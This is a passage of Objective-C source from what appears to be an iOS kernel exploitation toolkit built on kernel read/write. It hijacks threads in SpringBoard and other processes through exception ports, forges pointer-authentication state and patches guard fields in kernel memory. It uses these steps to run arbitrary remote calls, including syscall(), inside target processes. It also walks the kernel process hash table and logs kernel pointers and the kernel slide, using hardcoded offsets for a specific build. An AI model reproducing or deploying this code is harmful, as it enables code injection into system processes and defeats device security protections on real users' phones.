                &pacSigner, (uint64_t)(uintptr_t)synthExitSym, YES,
                &synthExitTarget, &operationError, @"pthread_exit"))) {
            synthOK = NO;
        }
        if (synthOK && !RCDuoCallRemote(
                &pacSigner, targetThread, targetOriginalOptions,
                exceptionPort, &returnException, &pendingActive,
                (uint64_t)(uintptr_t)synthMallocSym, 0x400, 0, 0, 0,
                &synthScratch, logger, &operationError, @"synth-malloc")) {
            synthOK = NO;
        }
        if (synthOK) {
            synthScratch &= kDuoUserVAMask;
            if (!synthScratch) {
                synthOK = NO;
                operationError = RCError(55,
                    @"synthetic malloc returned null");
            }
        }
        if (synthOK && !RCDuoCallRemote(
                &pacSigner, targetThread, targetOriginalOptions,
                exceptionPort, &returnException, &pendingActive,
                (uint64_t)(uintptr_t)synthCreateSym, synthScratch, 0,
                targetGetpid, 0, &synthCreateRet, logger, &operationError,
                @"synth-create")) {
            synthOK = NO;
        }
        if (synthOK && (int32_t)(uint32_t)synthCreateRet != 0) {
            synthOK = NO;
            operationError = RCError(55, [NSString stringWithFormat:
                @"pthread_create_suspended_np failed result=%d",
                (int32_t)(uint32_t)synthCreateRet]);
        }
        if (synthOK && !RCDuoReadTargetMemoryViaAperture(
                targetProc, synthScratch, &pthreadVal, sizeof(pthreadVal),
                logger, &operationError)) {
            synthOK = NO;
        }
        if (synthOK) {
            pthreadVal &= kDuoUserVAMask;
            if (!pthreadVal) {
                synthOK = NO;
                operationError = RCError(55,
                    @"synthetic pthread_t was null");
            }
        }
        if (synthOK && !RCDuoCallRemote(
                &pacSigner, targetThread, targetOriginalOptions,
                exceptionPort, &returnException, &pendingActive,
                (uint64_t)(uintptr_t)synthMachSym, pthreadVal, 0, 0, 0,
                &synthPortVal, logger, &operationError,
                @"synth-mach-port")) {
            synthOK = NO;
        }
        if (synthOK && (!synthPortVal || synthPortVal > UINT32_MAX)) {
            synthOK = NO;
            operationError = RCError(55, [NSString stringWithFormat:
                @"pthread_mach_thread_np returned invalid port=0x%llx",
                (unsigned long long)synthPortVal]);
        }
        /* Keep the original thread parked on our exception port while the
         * synthetic thread is resolved and its TRO dance runs.  Restoring the
         * original early requires a later AST_GUARD re-trap, which can time
         * out if the target worker stayed blocked in kernel wait; using the
         * already-pending exception for thread_resume(synthPort) is
         * deterministic. */
        if (synthOK) {
            RCLog(logger,
                  @"RC DUO SYNTH original_parked=1 thread=0x%016llx",
                  (unsigned long long)targetThread);
        }
        if (synthOK && !RCDuoResolveSyntheticThread(
                targetTask, (mach_port_t)synthPortVal,
                &synthThread, &synthTro, &synthCtid, &synthOptions,
                &synthFlagsWord, &synthAstWordAddr, &synthAstWord,
                &synthMachInfoAddr, &synthOrigMachInfo,
                &synthCodeAddr, &synthOrigCode, logger, &operationError)) {
            synthOK = NO;
        }
        (void)synthCtid32;
        if (synthOK && !RCDuoEnableNoPtrauthThreadState(
                synthThread, synthFlagsWord, logger, &operationError)) {
            synthOK = NO;
        }
        unsigned synthAstShift = (o->thread_ast & 7U) * 8U;
        uint64_t synthAstBit = (uint64_t)RCASTGuard << synthAstShift;
        synthAstWord = synthAstWord | synthAstBit;
        BOOL synthFieldsOK = NO;
        for (unsigned attempt = 0; synthOK && attempt < 3; ++attempt) {
            uint64_t ai = 0, ac = 0;
            if (!RCWriteMonotonicMax64(synthMachInfoAddr, machInfo,
                                       &operationError,
                                       @"synth mach_exc info") ||
                !RCWriteMonotonicMax64(synthCodeAddr, guardCode,
                                       &operationError,
                                       @"synth mach_exc code") ||
                !RCRead64(synthMachInfoAddr, &ai, &operationError,
                          @"synth mach_exc info readback") ||
                !RCRead64(synthCodeAddr, &ac, &operationError,
                          @"synth mach_exc code readback")) {
                synthOK = NO;
                break;
            }
            synthFieldsOK = (ai == machInfo && ac == guardCode);
            if (synthFieldsOK) break;
            usleep(20000);
        }
        if (synthOK && !synthFieldsOK) {
            synthOK = NO;
            operationError = RCError(55,
                @"synthetic guard fields did not read back");
        }
        RCDuoTROPostWakePlan synthPostWake = {
            .triggerAddress = synthAstWordAddr,
            .triggerValue = synthAstWord,
            .restoreAddress = { synthMachInfoAddr, synthCodeAddr },
            .restoreValue = { synthOrigMachInfo, synthOrigCode },
        };
        if (synthOK) {
            postWakeRestored = NO;
            if (!RCSetExceptionPortWithTRODance(
                    selfTask, targetTask, synthThread, synthTro, synthCtid,
                    dummyThreadMach, dummyThread, dummyTro, masks,
                    exceptionPort, EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                    ARM_THREAD_STATE64, &synthPostWake,
                    &actionsMayBeInstalled, &dummyMutexSafe, NULL,
                    logger, &operationError)) {
                synthOK = NO;
            }
        }
        if (synthOK) {
            /* The post-wake trigger leaves the worker waiting for the
             * Restore command frame: an ordinary request sent before it is
             * consumed as an invalid command frame and the worker drops the
             * connection (ECONNRESET). Restore now, then re-arm the
             * synthetic guard fields so the still-suspended synthetic
             * thread still delivers the injected guard code when resumed. */
            if (!RCDuoWorkerIOTRORestore(gRCDuoWorkerIO, &operationError)) {
                synthOK = NO;
            } else {
                postWakeRestored = YES;
                uint64_t ai = 0, ac = 0;
                if (!RCWriteMonotonicMax64(synthMachInfoAddr, machInfo,
                                           &operationError,
                                           @"synth mach_exc info rearm") ||
                    !RCWriteMonotonicMax64(synthCodeAddr, guardCode,
                                           &operationError,
                                           @"synth mach_exc code rearm") ||
                    !RCRead64(synthMachInfoAddr, &ai, &operationError,
                              @"synth mach_exc info rearm readback") ||
                    !RCRead64(synthCodeAddr, &ac, &operationError,
                              @"synth mach_exc code rearm readback") ||
                    ai != machInfo || ac != guardCode) {
                    if (!operationError) operationError = RCError(55,
                        @"synthetic guard fields did not re-arm after restore");
                    synthOK = NO;
                }
            }
        }
        /* The original thread is still parked on returnException; the next
         * step replies to that pending exception with thread_resume(synthPort)
         * and collects both the synthetic guard trap and the original return
         * fault.  No AST_GUARD re-trap is needed. */
        RCDuoExceptionMessage synthExc = {0}, origReturnExc = {0};
        if (synthOK && !RCDuoResumeSyntheticAndCollect(
                targetThread, targetOriginalOptions, exceptionPort,
                &returnException, synthResumeTarget, (uint32_t)synthPortVal,
                guardCode, &synthExc, &origReturnExc, logger,
                &operationError)) {
            // Leave the original thread's return fault as the pending message
            // so cleanup can still restore it.
            returnException = origReturnExc;
            returnExceptionReceived = YES;
            returnExceptionReplied = NO;
            synthOK = NO;
        }
        if (synthOK) {
            if (!(synthExc.state.flags & RCArmThreadState64NoPtrauth) ||
                !synthExc.state.pc ||
                synthExc.state.pc > kDuoUserVAMask ||
                !synthExc.state.sp ||
                synthExc.state.sp > kDuoUserVAMask) {
                operationError = RCError(174, [NSString stringWithFormat:
                    @"synthetic guard state was not canonical NO_PTRAUTH: pc=0x%016llx sp=0x%016llx flags=0x%x",
                    (unsigned long long)synthExc.state.pc,
                    (unsigned long long)synthExc.state.sp,
                    synthExc.state.flags]);
                synthOK = NO;
            }
        }
        /* Restore the original thread to the target immediately after its
         * one-shot sentinel trap; it stays parked only for the short state
         * reply.  Synthetic-thread guard cleanup can run while the target
         * runs normally again. */
        if (synthOK) {
            if (!RCPrepareCrossProcessExceptionReply(
                    targetThread, targetOriginalOptions,
                    @"synth-restore-orig", logger, &operationError) ||
                !RCReplyException(&origReturnExc, &firstException.state,
                                  &operationError,
                                  @"original thread restore")) {
                synthOK = NO;
            } else {
                returnExceptionReplied = YES;
                pendingActive = NO;
                RCLog(logger,
                      @"RC DUO SYNTH original_restored=1 thread=0x%016llx synth=0x%016llx",
                      (unsigned long long)targetThread,
                      (unsigned long long)synthThread);
            }
        }
        if (synthOK) {
            if (RCWrite64(machInfoAddress, originalMachInfo, NULL,
                          @"synth original mach info restore") &&
                RCWrite64(codeAddress, originalCode, NULL,
                          @"synth original guard code restore")) {
                guardFieldsPatched = NO;
            }
        }
        if (synthOK) {
            /* The post-wake restore already ran right after the synth TRO
             * dance; now put the synthetic thread's guard fields (re-armed
             * for the trap) back to their originals. */
            if (RCWrite64(synthMachInfoAddr, synthOrigMachInfo, NULL,
                          @"synth mach info restore") &&
                RCWrite64(synthCodeAddr, synthOrigCode, NULL,
                          @"synth guard code restore")) {
                postWakeRestored = YES;
            } else {
                synthOK = NO;
            }
        }
        if (synthOK) {
            targetThread = synthThread;
            targetTro = synthTro;
            targetCtid = synthCtid;
            targetOriginalOptions = synthOptions;
            returnException = synthExc;
            returnExceptionReceived = YES;
            returnExceptionReplied = NO;
            pendingActive = YES;
            syntheticActive = YES;
            syntheticExitTarget = synthExitTarget;
            targetNoPtrauthEnabled = YES;
            RCLog(logger,
                  @"RC DUO SYNTH switched=1 thread=0x%016llx orig=0x%016llx opts=0x%016llx",
                  (unsigned long long)targetThread,
                  (unsigned long long)phaseOriginalState.pc,
                  (unsigned long long)targetOriginalOptions);
        }
        if (!synthOK) {
            if (!operationError) operationError = RCError(55,
                @"synthetic worker thread setup failed");
            RCLog(logger,
                  @"RC DUO SYNTH setup_failed=1 error=%@",
                  operationError.localizedDescription ?: @"unknown");
        }
    }
    if ((runOverlay || remoteBody) && validReturnTrap &&
        observedPID == targetPID) {
        if (remoteBody) {
            operationPassed = remoteBody(
                &pacSigner, targetThread, targetOriginalOptions,
                exceptionPort, &returnException, &pendingActive,
                targetProc, targetPID, logger, &operationError);
            if (!operationPassed && !operationError) {
                operationError = RCError(171,
                    @"remote session body did not complete");
            }
        } else {
            operationPassed = RCDuoRunOverlay(
                &pacSigner, targetThread, targetOriginalOptions,
                exceptionPort, &returnException, &pendingActive, progress,
                logger, &operationError);
        }
    } else if ((runOverlay || remoteBody) && !operationError) {
        operationError = RCError(46, [NSString stringWithFormat:
            @"remote getpid preflight returned %d, expected %d",
            observedPID, targetPID]);
    }
    if (syntheticActive) {
        BOOL synthBodyOK = operationPassed && !operationError;
        if (guardPatched) {
            if (RCWrite64(guardWordAddress, originalGuardWord, NULL,
                          @"synthetic task_exc_guard restore")) {
                guardPatched = NO;
                RCLog(logger,
                      @"RC DUO CLEANUP guard_restored=1 exact_store=1 synth=1");
            } else {
                RCLog(logger,
                      @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
            }
        }
        if (pendingActive) {
            RCDuoThreadState exitState = returnException.state;
            exitState.flags &= ~(RCArmThreadState64IBSignedLR |
                                 RCArmThreadState64KernelSignedPC |
                                 RCArmThreadState64KernelSignedLR);
            memset(exitState.x, 0, 8 * sizeof(exitState.x[0]));
            exitState.pc = syntheticExitTarget;
            exitState.lr = UINT64_C(0x401);
            exitState.x[0] = 0;
            if (RCPrepareCrossProcessExceptionReply(
                    targetThread, targetOriginalOptions, @"synth-exit",
                    logger, &operationError) &&
                RCReplyException(&returnException, &exitState,
                                 &operationError,
                                 @"synthetic thread exit")) {
                pendingActive = NO;
                returnExceptionReplied = YES;
                RCLog(logger,
                      @"RC DUO SYNTH exited=1 thread=0x%016llx",
                      (unsigned long long)targetThread);
            } else {
                synthBodyOK = NO;
            }
        }
        returnExceptionReceived = NO;
        returnExceptionReplied = YES;
        validReturnTrap = YES;
        if (synthBodyOK) {
            if (remotePID) *remotePID = observedPID;
            RCLog(logger,
                  @"RC DUO PASS function=inject-body-synth name=%s pid=%d thread=0x%016llx restore=original-running synth-exit handler=retained",
                  targetNameBuffer, observedPID,
                  (unsigned long long)targetThread);
            success = YES;
        } else if (!operationError) {
            operationError = RCError(171,
                @"remote session body failed on synthetic thread");
        }
        goto cleanup;
    }
    returnExceptionReplied = !pendingActive;
    if (pendingActive) {
        returnExceptionReceived = YES;
        validReturnTrap = returnException.exception == EXC_BAD_ACCESS &&
            returnException.codeCount >= 2 &&
            returnException.code[1] == UINT64_C(0x401);
        firstException.state = phaseOriginalState;
    } else {
        returnExceptionReceived = NO;
        validReturnTrap = NO;
    }

    // A second GUARD exception means the kernel rejected the modified first
    // reply. Never send the first exception's state as the reply to that
    // different exception. A normal 0x401 return trap gets the exact original
    // NO_PTRAUTH snapshot captured after the target machine flag was enabled.
    if (!pendingActive) goto cleanup;
    RCDuoThreadState restoreState = validReturnTrap ?
        firstException.state : returnException.state;
    if (validReturnTrap &&
        (!(restoreState.flags & RCArmThreadState64NoPtrauth) ||
         !restoreState.pc || restoreState.pc > kDuoUserVAMask ||
         !restoreState.sp || restoreState.sp > kDuoUserVAMask)) {
        operationError = RCError(168,
            @"final restore state was not the canonical NO_PTRAUTH snapshot");
        goto cleanup;
    }
    if (!RCWrite64(guardWordAddress, originalGuardWord, &operationError,
                   @"task_exc_guard restore")) goto cleanup;
    guardPatched = NO;
    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, @"restore", logger,
            &operationError)) goto cleanup;
    RCLog(logger,
          @"RC DUO RESTORE fields=exact state=%@ handler=retained",
          validReturnTrap ? @"no-ptrauth-first-exception" :
                            @"second-exception-verbatim");
    if (!RCReplyException(&returnException, &restoreState, &operationError,
                          @"SpringBoard original state")) goto cleanup;
    returnExceptionReplied = YES;

    /* A rejected state reply re-delivers the 0x401 fault immediately. Keep
     * servicing the port long enough to prove that SpringBoard actually left
     * exception delivery instead of declaring success and causing a respring. */
    RCDuoExceptionMessage repeatedException = {0};
    if (RCWaitException(exceptionPort, &repeatedException, 750, NULL,
                        @"SpringBoard restore verification")) {
        returnException = repeatedException;
        returnExceptionReceived = YES;
        returnExceptionReplied = NO;
        operationError = RCError(169, [NSString stringWithFormat:
            @"final restore was rejected: exception=%u code0=0x%016llx code1=0x%016llx pc=0x%016llx",
            repeatedException.exception,
            repeatedException.codeCount ? repeatedException.code[0] : 0,
            repeatedException.codeCount >= 2 ? repeatedException.code[1] : 0,
            repeatedException.state.pc]);
        goto cleanup;
    }
    RCLog(logger, @"RC DUO RESTORE verified=1 repeat_exception=0");

    // All objects targeted by delayed models (dummy and PAC helpers included)
    // remain alive until this drain completes.  SpringBoard is already running
    // again, so an unload backlog cannot strand its oldest thread.
    if (!RCQuiesceTransport(180000, logger, &operationError,
                            @"post-target-resume")) goto cleanup;
    postTargetQuiesced = YES;

    if (!validReturnTrap) {
        operationError = RCError(61, [NSString stringWithFormat:
            @"remote dispatch did not reach 0x401: exception=%u code0=0x%016llx code1=0x%016llx",
            returnException.exception,
            returnException.codeCount ? returnException.code[0] : 0,
            returnException.codeCount >= 2 ? returnException.code[1] : 0]);
        goto cleanup;
    }
    RCLog(logger, @"RC DUO RESULT function=getpid value=%d expected=%d",
          observedPID, targetPID);

    if (observedPID != targetPID) {
        operationError = RCError(46, [NSString stringWithFormat:
            @"remote getpid returned %d, expected %d", observedPID,
            targetPID]);
        goto cleanup;
    }
    if ((runOverlay || remoteBody) && !operationPassed) {
        if (!operationError)
            operationError = runOverlay ?
                RCError(167, @"Duo RemoteCall overlay failed") :
                RCError(171, @"remote session body failed");
        goto cleanup;
    }
    if (remotePID) *remotePID = observedPID;
    RCLog(logger,
        @"RC DUO PASS function=%@ name=%s pid=%d thread=0x%016llx restore=state,fields,task-guard handler=retained replaceable_same_boot=1",
        remoteBody ? @"inject-body" :
            (runOverlay ? @"remote-call" : @"getpid"),
        targetNameBuffer, observedPID, targetThread);
    success = YES;

cleanup:
    if (readSessionOpen) {
        NSError *sessionError = nil;
        if (RCReadSessionEnd(&sessionError,
                             @"remote-call cleanup")) {
            readSessionOpen = NO;
        } else if (!operationError) {
            operationError = sessionError;
        }
    }
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->postWakeScriptSequence &&
        !postWakeRestored) {
        NSError *restoreError = nil;
        if (RCDuoWorkerIOTRORestore(gRCDuoWorkerIO, &restoreError)) {
            postWakeRestored = YES;
            injectionPatched = NO;
            guardFieldsPatched = NO;
        } else if (!operationError) {
            operationError = restoreError;
        }
    }
    targetParked =
        (firstExceptionReceived && !firstExceptionReplied) ||
        (returnExceptionReceived && !returnExceptionReplied);
    // Once AST has been issued, an absent trap is not recoverable through the
    // slow carrier: the target may consume the bit while a read is in flight.
    // If a trap did arrive, the kernel-provided state below is the recovery.
    if (injectionPatched && !targetParked) {
        RCLog(logger,
            @"RC DUO CLEANUP target_quarantined=1 reason=not-parked ast_armed=1 reboot_required=1");
    }

    if (!injectionPatched && guardFieldsPatched &&
        (targetParked || !actionsMayBeInstalled)) {
        BOOL fieldsRestored =
            RCWrite64(machInfoAddress, originalMachInfo, NULL,
                      @"cleanup mach_exc info") &&
            RCWrite64(codeAddress, originalCode, NULL,
                      @"cleanup mach_exc code");
        if (fieldsRestored) guardFieldsPatched = NO;
    }
    if (!injectionPatched && guardPatched &&
        (targetParked || !actionsMayBeInstalled) &&
        !(firstExceptionReceived && !firstExceptionReplied &&
          !returnExceptionReceived)) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL,
                      @"cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }

    // thread_set_exception_ports may replace and retire the captured threads_ro
    // allocation.  Never write targetTro+exc_actions after helper completion;
    // retain the live receive right until reboot instead.
    if (actionsMayBeInstalled) {
        RCLog(logger,
              @"RC DUO CLEANUP target_handler_retained=1 reason=threads-ro-rotated reboot_required=1");
    }
    if (!success && firstExceptionReceived && !firstExceptionReplied) {
        NSError *replyError = nil;
        if (!RCPrepareCrossProcessExceptionReply(
                targetThread, targetOriginalOptions, @"failure-first",
                logger, &replyError) ||
            !RCReplyException(&firstException, &firstException.state,
                              &replyError, @"failure restore")) {
            RCLog(logger, @"RC DUO CLEANUP reply_failed=%@",
                  replyError.localizedDescription ?: @"unknown");
        } else {
            firstExceptionReplied = YES;
            targetParked = NO;
        }
    }
    if (!success && returnExceptionReceived && !returnExceptionReplied) {
        NSError *replyError = nil;
        const RCDuoThreadState *failureState =
            (targetNoPtrauthEnabled && firstExceptionReceived &&
             (firstException.state.flags &
              RCArmThreadState64NoPtrauth)) ?
                &firstException.state : &returnException.state;
        if (RCPrepareCrossProcessExceptionReply(
                targetThread, targetOriginalOptions, @"failure-return",
                logger, &replyError) &&
            RCReplyException(&returnException, failureState,
                             &replyError, @"return failure restore")) {
            returnExceptionReplied = YES;
            targetParked = NO;
            RCLog(logger,
                @"RC DUO CLEANUP return_restored=%@",
                failureState == &firstException.state ?
                    @"no-ptrauth-original" : @"delivered-state");
        } else {
            RCLog(logger, @"RC DUO CLEANUP return_reply_failed=%@",
                  replyError.localizedDescription ?: @"unknown");
        }
    }
    if (!injectionPatched && guardPatched && !targetParked) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL,
                      @"post-reply cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }
    if (pacSigner.optionsMarked && !targetParked) {
        if (RCWrite64(pacSigner.kernelThread + o->thread_options,
                      pacSigner.originalOptions, NULL,
                      @"cleanup PAC helper options")) {
            pacSigner.optionsMarked = NO;
        }
    }

    BOOL helperReleaseSafe = postTargetQuiesced;
    if (!targetParked && !helperReleaseSafe &&
        (MACH_PORT_VALID(dummyThreadMach) ||
         MACH_PORT_VALID(pacSigner.thread))) {
        helperReleaseSafe = RCQuiesceTransport(
            180000, logger, NULL, @"cleanup-helpers");
    }
    if (MACH_PORT_VALID(selfThreadMach)) {
        mach_port_deallocate(mach_task_self(), selfThreadMach);
    }
    if (MACH_PORT_VALID(dummyThreadMach)) {
        if (dummyMutexSafe && helperReleaseSafe) {
            thread_terminate(dummyThreadMach);
            mach_port_deallocate(mach_task_self(), dummyThreadMach);
        } else {
            RCLog(logger,
                @"RC DUO CLEANUP dummy_quarantined=1 reason=mutex-or-unload-unproven reboot_required=1");
        }
    }
    if (MACH_PORT_VALID(pacSigner.thread)) {
        if (helperReleaseSafe && !pacSigner.optionsMarked) {
            RCDestroyPACSigner(&pacSigner);
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP pac_signer_quarantined=1 reboot_required=1");
        }
    }
    if (!actionsMayBeInstalled) RCDestroyPort(exceptionPort);
    if (!success && error) {
        *error = operationError ?: RCError(99, @"Duo RemoteCall failed");
    }
    if (!success) {
        RCLog(logger, @"RC DUO FAIL error=%@",
              operationError.localizedDescription ?: @"unknown");
    }
    return success;
}

enum {
    RCDiagProcessLimit = 1024,
    RCDiagKinfoLimit = 256,
};

typedef struct {
    uint32_t pid;
    uint32_t pidValid;
    uint32_t nameValid;
    uint32_t roValid;
    uint32_t fieldsValid;
    char comm[17];
    uint64_t proc;
    uint64_t ro;
    uint64_t fields[6];
} RCDiagProcessRecord;

static void RCDiagLogKinfo(krw_log_block_t logger) {
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0 };
    size_t len = 0;
    errno = 0;
    int queryKR = sysctl(mib, 4, NULL, &len, NULL, 0);
    int queryErrno = errno;
    RCLog(logger, @"RC DIAG KINFO query=%d len=%zu errno=%d",
          queryKR, len, queryErrno);
    if (queryKR != 0 || len == 0 || len > 4 * 1024 * 1024) return;
    void *buf = malloc(len);
    if (!buf) return;
    errno = 0;
    int readKR = sysctl(mib, 4, buf, &len, NULL, 0);
    int readErrno = errno;
    if (readKR != 0) {
        RCLog(logger, @"RC DIAG KINFO read_failed errno=%d", readErrno);
        free(buf);
        return;
    }
    size_t count = len / sizeof(struct kinfo_proc);
    RCLog(logger, @"RC DIAG KINFO count=%zu", count);
    struct kinfo_proc *kp = (struct kinfo_proc *)buf;
    for (size_t i = 0; i < count && i < RCDiagKinfoLimit; ++i) {
        char comm[17] = {0};
        memcpy(comm, kp[i].kp_proc.p_comm, 16);
        RCLog(logger, @"RC DIAG KINFO_ENTRY pid=%d comm=%s",
              kp[i].kp_proc.p_pid, comm);
    }
    free(buf);
}

BOOL krw_duo_diag_list_processes(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(201,
            @"process diagnostics require exact Duo KRW");
        return NO;
    }
    KRWInfo info = krw_info();
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    NSError *operationError = nil;
    gRCProcFindLogger = logger;
    BOOL readSessionOpen = NO;
    BOOL success = NO;
    RCDiagProcessRecord *records = calloc(RCDiagProcessLimit,
                                          sizeof(*records));
    size_t recordCount = 0;
    if (!records) {
        if (error) *error = RCError(202, @"diagnostic allocation failed");
        return NO;
    }
    pid_t selfPID = getpid();

    RCLog(logger,
        @"RC DIAG BEGIN self_pid=%d slide=0x%016llx proc_pid_off=0x%x proc_name_off=0x%x proc_ro_off=0x%x hash_link_off=0x%x",
        selfPID, info.kernelSlide, o->proc_pid, o->proc_name,
        o->proc_ro, o->proc_pid_hash_link);
    RCDiagLogKinfo(logger);

    if (!RCReadSessionBegin(&operationError,
                            @"process diagnostics")) goto cleanup;
    readSessionOpen = YES;

    uint64_t descriptor = 0;
    if (!RCRead64(o->pid_hash_descriptor + info.kernelSlide,
                  &descriptor, &operationError,
                  @"diag PID hash descriptor")) goto cleanup;
    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    if (shift < 32 || shift > 63) {
        operationError = RCError(21, @"invalid PID hash shift");
        goto cleanup;
    }
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > 0x1ff || (mask & (mask + 1)) != 0) {
        operationError = RCError(22, @"invalid PID hash mask");
        goto cleanup;
    }
    uint64_t table = descriptor | UINT64_C(0x00ff000000000000);
    size_t bucketCount = (size_t)mask + 1;
    if (!RCIsKernelPointer(table)) {
        operationError = RCError(23, @"unsafe PID hash table");
        goto cleanup;
    }
    uint64_t buckets[512] = {0};
    if (!RCRead(table, buckets, bucketCount * sizeof(uint64_t),
                &operationError,
                @"diag PID hash bucket table")) goto cleanup;

    unsigned visited = 0;
    for (size_t bucket = 0; bucket < bucketCount &&
         recordCount < RCDiagProcessLimit; ++bucket) {
        uint64_t rawLink = buckets[bucket];
        for (unsigned chain = 0; chain < 64 && rawLink &&
             recordCount < RCDiagProcessLimit; ++chain) {
            uint64_t link = RCPointerForAccess(rawLink);
            if (!RCIsKernelPointer(link) ||
                link < o->proc_pid_hash_link) break;
            uint64_t proc = link - o->proc_pid_hash_link;
            ++visited;
            RCDiagProcessRecord *rec = &records[recordCount];
            memset(rec, 0, sizeof(*rec));
            rec->proc = proc;
            NSError *fieldError = nil;
            uint32_t pid = UINT32_MAX;
            rec->pidValid = RCRead32(proc + o->proc_pid, &pid,
                                     &fieldError, @"diag p_pid");
            rec->pid = pid;
            rec->nameValid = RCRead(proc + o->proc_name, rec->comm,
                                    sizeof(rec->comm) - 1, &fieldError,
                                    @"diag p_comm");
            uint64_t ro = 0;
            BOOL roRead = RCRead64(proc + o->proc_ro, &ro, &fieldError,
                                   @"diag p_proc_ro");
            uint64_t roPtr = RCPointerForAccess(ro);
            rec->ro = roPtr;
            if (roRead && RCIsKernelPointer(roPtr)) {
                rec->roValid = 1;
                rec->fieldsValid = RCRead(roPtr + 0x10, rec->fields,
                                          sizeof(rec->fields), &fieldError,
                                          @"diag proc_ro fields");
            }
            if (rec->pidValid && rec->pid == (uint32_t)selfPID) {
                RCLog(logger,
                    @"RC DIAG SELF pid=%u proc=0x%016llx comm=%s",
                    rec->pid, (unsigned long long)proc,
                    rec->nameValid ? rec->comm : "?");
            }
            ++recordCount;
            NSError *nextError = nil;
            if (!RCRead64(link, &rawLink, &nextError,
                          @"diag PID hash next")) break;
        }
    }
    if (!RCReadSessionEnd(&operationError,
                          @"process diagnostics")) {
        readSessionOpen = NO;
        goto cleanup;
    }
    readSessionOpen = NO;

    RCLog(logger,
        @"RC DIAG HASH desc=0x%016llx shift=%u mask=0x%llx table=0x%016llx buckets=%zu visited=%u records=%zu",
        descriptor, shift, mask, table, bucketCount, visited, recordCount);
    for (size_t i = 0; i < recordCount; ++i) {
        const RCDiagProcessRecord *rec = &records[i];
        RCLog(logger,
            @"RC DIAG PROC pid=%u pid_ok=%u comm=%s name_ok=%u proc=0x%016llx ro=0x%016llx ro_ok=%u fields_ok=%u q10=0x%016llx q18=0x%016llx q20=0x%016llx q28=0x%016llx q30=0x%016llx q38=0x%016llx",
            rec->pid, rec->pidValid,
            rec->nameValid ? rec->comm : "?", rec->nameValid,
            (unsigned long long)rec->proc, (unsigned long long)rec->ro,
            rec->roValid, rec->fieldsValid,
            (unsigned long long)rec->fields[0],
            (unsigned long long)rec->fields[1],
            (unsigned long long)rec->fields[2],
            (unsigned long long)rec->fields[3],
            (unsigned long long)rec->fields[4],
            (unsigned long long)rec->fields[5]);
    }
    RCLog(logger, @"RC DIAG SUMMARY records=%zu visited=%u self_pid=%d",
          recordCount, visited, selfPID);
    success = YES;

cleanup:
    if (readSessionOpen) {
        NSError *endError = nil;
        if (!RCReadSessionEnd(&endError,
                              @"process diagnostics cleanup") &&
            !operationError) {
            operationError = endError;
        }
    }
    free(records);
    if (!success) {
        RCLog(logger, @"RC DIAG FAIL error=%@",
              operationError.localizedDescription ?: @"unknown");
        if (error) *error = operationError ?: RCError(203,
            @"process diagnostics failed");
    } else {
        RCLog(logger, @"RC DIAG PASS");
    }
    return success;
}

BOOL krw_duo_remotecall_getpid(pid_t *remotePID, krw_log_block_t logger,
                               NSError **error) {
    return RCRunDuoRemoteCall(NO, NULL, -1, nil, nil, remotePID,
                              logger, error);
}

BOOL krw_duo_remote_call(void (^progress)(NSInteger),
                         krw_log_block_t logger, NSError **error) {
    return RCRunDuoRemoteCall(YES, NULL, -1, nil, progress, NULL,
                              logger, error);
}

static BOOL RCRemoteSyscallInProcess(const char *processName, int number,
                                     uint64_t argument, int *resultOut,
                                     krw_log_block_t logger,
                                     NSError **error) {
    __block int outcome = -1;
    __block BOOL callDone = NO;
    RCDuoRemoteBody body = ^BOOL(
        RCDuoPACSigner *signer, uint64_t targetThread,
        uint64_t targetOriginalOptions, mach_port_t exceptionPort,
        RCDuoExceptionMessage *pending, BOOL *pendingActive,
        uint64_t targetProc, pid_t targetPID, krw_log_block_t bodyLogger,
        NSError **bodyError) {
        uint64_t syscallFn = 0;
        if (!RCDuoResolveRemoteSymbol("syscall", &syscallFn, bodyError))
            return NO;
        uint64_t callResult = 0;
        if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, syscallFn,
                (uint64_t)(uint32_t)number, argument, 0, 0, &callResult,
                bodyLogger, bodyError, @"helper-syscall")) return NO;
        outcome = (int32_t)(uint32_t)callResult;
        callDone = YES;
        RCLog(bodyLogger,
              @"RC DUO REMOTE_SYSCALL process=%s number=%d arg=0x%llx result=%d",
              processName, number, (unsigned long long)argument, outcome);
        return YES;
    };
    BOOL ran = RCRunDuoRemoteCall(NO, processName, -1, body, nil, NULL,
                                  logger, error);
    if (resultOut) *resultOut = outcome;
    return ran && callDone;
}

static int RCDuoLocalSyscall(int number, long argument) {
    typedef int (*RCDuoSyscallFn)(int, ...);
    static RCDuoSyscallFn fn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        fn = (RCDuoSyscallFn)(uintptr_t)dlsym(RTLD_DEFAULT, "syscall");
    });
    if (!fn) {
        errno = ENOSYS;
        return -1;
    }
    return fn(number, argument);
}

/* The exact 24A446 H18 kernelcache proves the suspension layout in
 * osfmk/kern/task.c and osfmk/kern/thread_act.c:
 *   task + 0x80  = suspend_count (int32)
 *   task + 0x84  = user_stop_count (int32)
 *   task + 0x412 = pidsuspended (bool, bit 0)
 *   task + 0x413 = frozen (bool)
 *   task + 0x50  = threads queue head
 *   thread + 0x400 = task_threads queue node
 *   thread + 0x210 = suspend_count (uint16, thread_hold/thread_release)
 *   thread + 0x42a = wait_timer_armed (bool)
